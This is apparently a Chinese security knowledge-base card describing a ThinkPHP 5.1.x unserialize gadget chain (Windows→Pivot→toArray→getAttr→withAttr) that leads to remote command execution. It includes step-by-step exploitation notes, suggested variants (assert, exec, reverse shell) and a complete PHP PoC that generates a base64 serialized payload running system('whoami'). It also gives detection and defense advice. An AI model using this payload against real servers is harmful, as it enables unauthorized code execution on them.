---
id: web-php-deserialization-thinkphp51-windows-pivot-withattr-closure-rce
title: ThinkPHP 5.1.x 反序列化链二：Windows→Pivot 的 __toString 走 toArray→getAttr，withAttr 数组里的函数名被当变量函数执行
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp51-windows-pivot-attribute-withattr-closure-rce
aliases:
- TP5.1 withAttr 回调链
- getAttr 闭包变量函数执行
- Pivot 析构 toArray getAttr system
- Windows file_exists 触发 withAttr
- ThinkPHP 5.1 反序列化链二
tags:
- php
- thinkphp
- deserialization
- pop-chain
- destruct
- tostring
- callback
- withattr
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V844
  verified_at: '2026-11-16T04:46:51+08:00'
  notes: 已对照原文与 27 张图核对：Windows::__destruct→removeFiles→file_exists→Pivot::__toString→toJson→toArray→getAttr→withAttr 变量函数链与图 22/23/27 一致；PoC 中 data/withAttr 私有属性作用域与原文一致；dedup 与 TP6/TP8 withAttr 卡为不同版本实现，append_scenario 成立；原文仅给环境 5.1.38 未给受影响区间，versions 留空；PoC 未在本机复跑
affected_versions: ThinkPHP 5.1.x（原文调试环境 5.1.38）
---

## 一句话结论

ThinkPHP 5.1.x 的反序列化链二在链一的前半段（`Windows::__destruct→removeFiles→file_exists→Pivot::__toString→toJson→toArray`）之后不再绕道 `Request::__call`：`toArray` 遍历 `data` 时对普通键调用 `getAttr($key)`，而 `Attribute::getAttr` 里只要 `withAttr[$fieldName]` 命中，就执行 `$closure = $this->withAttr[$fieldName]; $value = $closure($value, $this->data);` —— `withAttr` 是可控数组，把 `['system'=>'system']` 与 `data=['system'=>'whoami']` 组合，就等价于 `system('whoami', $data)`，直接命令执行；`$fieldName` 由 `Loader::parseName` 得到，全小写键名可原样通过。

## 原理

- **入口与链一相同**：`think\process\pipes\Windows::__destruct()` 调 `removeFiles()`，对 `$this->files` 的每个元素执行 `file_exists($filename)`；元素为对象时 PHP 先调其 `__toString`。把元素设为 `think\model\Pivot`（抽象类 `think\Model` 的具体子类），即可借用 Model 通过 trait 组合的 `Conversion::__toString`。
- **__toString 落到 toArray**：`Conversion::__toString()` 返回 `$this->toJson()`，`toJson()` 返回 `json_encode($this->toArray(), $options)`；真实危险动作发生在 `toArray()`。
- **toArray 的取值分支**：`$data = array_merge($this->data, $this->relation); foreach ($data as $key => $val) { ... }`；当 `$val` 不是 Model/ModelCollection、`visible` 中没有同名键、且 `hidden` 中没有同名键、`hasVisible` 为假时，执行 `$item[$key] = $this->getAttr($key)`。payload 保持 `append`/`visible`/`hidden` 为空即可命中该分支。
- **getAttr 的 withAttr 回调**：`getAttr($name)` 先 `$value = $this->getData($name)` 从 `data` 取出 `$name` 对应的值（可控）；随后 `$fieldName = Loader::parseName($name)`，`if (isset($this->withAttr[$fieldName]))` 成立时 `$closure = $this->withAttr[$fieldName]; $value = $closure($value, $this->data);`。
- **为什么等价于任意函数调用**：PHP 中数组元素为字符串函数名时，`$closure(...)` 就是变量函数调用（`system`、`exec`、`assert` 等）。第一个参数是可 controlled 的 `data[$name]`，第二个参数是整个 `data` 数组；PHP 会忽略函数签名之外的多余参数，所以 `system` 只用第一个参数，`data=['system'=>'whoami']` 即执行 `whoami`。
- **parseName 不构成阻碍**：`Loader::parseName($name)` 只做去下划线转驼峰/转小写等处理；键名取全小写（如 `system`）时返回值与原键一致，`withAttr` 同名键即可命中。若键名含大写或下划线，需要按 parseName 的转换规则同步写法。
- **链路是"通用 unserialize 面"而非框架路由**：反序列化入口可以是文章演示控制器中对 `$_GET['a']` 先 `base64_decode` 再 `unserialize` 的写法；一旦对象图被还原，`Windows` 析构即沿上述链闭合，不需要真实请求参数承载命令（命令在 `data` 值里）。

## 触发条件

- 存在可控的 `unserialize()` 入口（或其它反序列化面），未使用 `allowed_classes` 白名单。
- 目标为 ThinkPHP 5.1.x（文章调试环境 5.1.38 / PHP 7.3.4），`think\process\pipes\Windows`、`think\model\Pivot`、`think\Model` 的 `Attribute`/`Conversion` trait 存在，属性名与可见性未被裁剪。
- 目标未禁用 `system` 等执行函数；`data`/`withAttr` 的键名需满足 `Loader::parseName` 转换后一致。

## 利用步骤

1. 按目标版本确认 `think\model\concern\Attribute::getAttr` 中存在 `$closure = $this->withAttr[$fieldName]; $value = $closure($value, $this->data);` 分支。
2. 构造对象图：`Windows.files=[Pivot]`；`Pivot` 的 `data=['system'=>'whoami']`、`withAttr=['system'=>'system']`（`append`/`visible`/`hidden` 保持空）；属性可见性按真实类（`data`、`withAttr` 为 Model 的私有属性，序列化名带类作用域前缀）。
3. `serialize()` 后按入口要求编码（如 `base64_encode` 塞进 `?a=`），触发 `Windows::__destruct`。
4. `toArray→getAttr` 走到 `$closure($value, $this->data)` 执行 `system('whoami')`；命令结果按 `toArray` 的 json 输出或异常/日志观察，无回显时换写文件、反弹 shell 等函数。
5. 变通：把 `withAttr` 的函数名换成 `assert` 并在 `data` 中放 PHP 代码，或换成 `exec` 等；多余第二个参数会被目标函数忽略。

## PoC

```php
<?php
namespace think{
    abstract class Model{
        private $data = [];
        private $withAttr = [];
        function __construct()
        {
            $this->withAttr = ['system' => 'system'];
            $this->data = ['system' => 'whoami'];
        }
    }
}
namespace think\model{
    class Pivot extends \think\Model{}
}
namespace think\process\pipes{
    class Pipes{}
    class Windows extends Pipes{
        private $files = [];
        function __construct(){
            $this->files = [new \think\model\Pivot()];
        }
    }
}
namespace{
    echo base64_encode(serialize(new \think\process\pipes\Windows()));
}
```

执行链：

```text
Windows::__destruct()
  → removeFiles() → file_exists($pivot) → Pivot::__toString()
    → toJson() → toArray()
      → foreach data as key => val（val 非 Model、visible/hidden 未命中）
        → getAttr('system')
          → getData('system') = 'whoami'
          → parseName('system') = 'system'
          → withAttr['system'] = 'system'
          → $closure($value, $this->data) = system('whoami', [...])
```

## 变体与关联

- **同前缀、不同终点（链一）**：`toArray` 的 append 分支走 `getAttr` 返回 Request 对象，经 `Request::__call→isAjax→param→input→filterValue` 的 `call_user_func` 执行命令；本链少了 `Request` 与 `call_user_func`，直接以变量函数闭合，对被裁剪 `Request` 相关类的环境更稳。
- **投递面变体**：同一 `Windows→Pivot→withAttr` gadget 可放进 phar metadata，由 `is_dir`/`file_exists` 等文件函数触发（KiteCMS 等场景）；也可来自 session/缓存反序列化。
- **框架迁移**：ThinkPHP 6 的对应实现在 `getAttr→getValue` 的 withAttr 分支，键名解析还受 `strict`/`convertNameToCamel` 影响，见 [[web-php-deserialization-thinkphp6-conversion-toarray-withattr-callback-rce]]。
- **关联**：[[web-php-deserialization-thinkphp51-windows-conversion-request-isajax-filtervalue-rce]]（链一全文）、[[web-php-deserialization-kitecms-phar-is-dir-upload-path-thinkphp5-rce]]（同 gadget 的 phar 投递）。

## 检测与防御

- 检测：序列化串中出现 `withAttr` 与函数名字符串、`data` 与 `withAttr` 同名键、`think\process\pipes\Windows` 类名；运行时关注 Model 反序列化后 `system`/`exec`/`assert` 等回调及异常子进程。
- 防御：禁止对用户输入 `unserialize`，必须用时加 `allowed_classes` 白名单（禁止 `think\*`）；升级并裁剪高危 gadget；`disable_functions` 覆盖执行类函数；不要用常量字符串以外的值填充 `withAttr`。
